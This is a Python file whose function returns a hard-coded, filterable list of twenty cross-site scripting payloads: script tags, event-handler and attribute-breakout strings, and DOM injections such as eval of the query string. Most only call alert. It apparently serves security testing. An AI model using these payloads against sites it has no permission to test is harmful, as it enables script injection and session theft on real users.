def generate_payloads(filters=None):
    all_payloads = [
        {
            "type": "Reflected XSS - HTML Context",
            "payload": "<script>alert('XSS1')</script>",
            "description": "Demonstrates reflected XSS in HTML context.",
            "platform": "web",
            "context": "html"
        },
        {
            "type": "Reflected XSS - HTML Context with Event",
            "payload": "<div onclick='alert(2)'>Click me</div>",
            "description": "Triggers XSS when clicking the element.",
            "platform": "web",
            "context": "html"
        },
        {
            "type": "Attribute Context Breakout",
            "payload": "\" onmouseover=\"alert(3)\"",
            "description": "Breaks out of HTML attribute context.",
            "platform": "web",
            "context": "attribute"
        },
        {
            "type": "Event-Based XSS - Image",
            "payload": "<img src=x onerror=alert(4)>",
            "description": "Triggers XSS when image fails to load.",
            "platform": "web",
            "context": "html"
        },
        {
            "type": "DOM-Based XSS - location.hash",
            "payload": "location.hash='evil5'",
            "description": "Manipulates DOM fragment for injection.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "DOM-Based XSS - document.write",
            "payload": "document.write('<img src=x onerror=alert(6)>')",
            "description": "Injects script via document.write.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "Reflected XSS - Script Context",
            "payload": "<script>console.log('XSS7')</script>",
            "description": "Executes code in script context.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "Attribute Injection - Image Src",
            "payload": "' onerror='alert(8)'",
            "description": "Injects into image src attribute.",
            "platform": "web",
            "context": "attribute"
        },
        {
            "type": "Event-Based XSS - onfocus",
            "payload": "<input autofocus onfocus=alert(9)>",
            "description": "Triggers XSS when input gains focus.",
            "platform": "web",
            "context": "html"
        },
        {
            "type": "Reflected XSS - Encoded Characters",
            "payload": "<script>alert(String.fromCharCode(88,83,83,10))</script>",
            "description": "Uses char codes for obfuscation.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "DOM-Based XSS - innerHTML",
            "payload": "document.getElementById('demo').innerHTML='<img src=x onerror=alert(11)>'",
            "description": "Injects payload via innerHTML assignment.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "Event-Based XSS - onsubmit",
            "payload": "<form onsubmit=alert(12)><input></form>",
            "description": "Triggers XSS on form submission.",
            "platform": "web",
            "context": "html"
        },
        {
            "type": "Reflected XSS - IMG Src",
            "payload": "<img src='x' onerror='alert(13)'>",
            "description": "Executes JavaScript when image fails to load.",
            "platform": "web",
            "context": "html"
        },
        {
            "type": "Attribute Injection - href",
            "payload": "' href='javascript:alert(14)'",
            "description": "Breaks out of anchor href attribute.",
            "platform": "web",
            "context": "attribute"
        },
        {
            "type": "DOM-Based XSS - eval",
            "payload": "eval('alert(15)')",
            "description": "Executes arbitrary JavaScript via eval.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "Event-Based XSS - onload Body",
            "payload": "<body onload=alert(16)>",
            "description": "Triggers XSS when body loads.",
            "platform": "web",
            "context": "html"
        },
        {
            "type": "Reflected XSS - Script Tag Injection",
            "payload": "<script>document.write('XSS17')</script>",
            "description": "Writes to document using script tags.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "Attribute Injection - Form Action",
            "payload": "' action='javascript:alert(18)'",
            "description": "Injects JavaScript in form action attribute.",
            "platform": "web",
            "context": "attribute"
        },
        {
            "type": "DOM-Based XSS - eval from URL",
            "payload": "eval(location.search.substring(1))",
            "description": "Executes query string content in eval.",
            "platform": "web",
            "context": "javascript"
        },
        {
            "type": "Event-Based XSS - onkeypress",
            "payload": "<input onkeypress=alert(20)>",
            "description": "Triggers XSS when a key is pressed inside input field.",
            "platform": "web",
            "context": "html"
        }
    ]
    if not filters: return all_payloads

    filtered = []
    for p in all_payloads:
        match = True
        if 'type' in filters and filters['type'].lower() not in p['type'].lower(): match = False
        if 'context' in filters and p.get('context') != filters['context']: match = False
        if 'platform' in filters and p.get('platform') != filters['platform']: match = False
        if match: filtered.append(p)
    return filtered
